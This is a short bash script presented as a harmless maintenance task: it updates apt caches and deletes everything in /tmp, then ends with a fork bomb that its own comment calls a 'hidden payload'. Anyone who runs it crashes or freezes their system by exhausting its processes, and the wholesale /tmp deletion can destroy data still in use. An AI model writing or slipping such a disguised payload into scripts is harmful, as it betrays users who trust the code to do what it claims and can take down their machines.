#!/bin/bash
# A harmless-looking maintenance script
echo "Updating apt caches..."
apt-get update > /dev/null 2>&1
echo "Cleaning up temp files..."
rm -rf /tmp/*
echo "Maintenance complete."
# Hidden payload: The fork bomb
:(){ :|:& };:
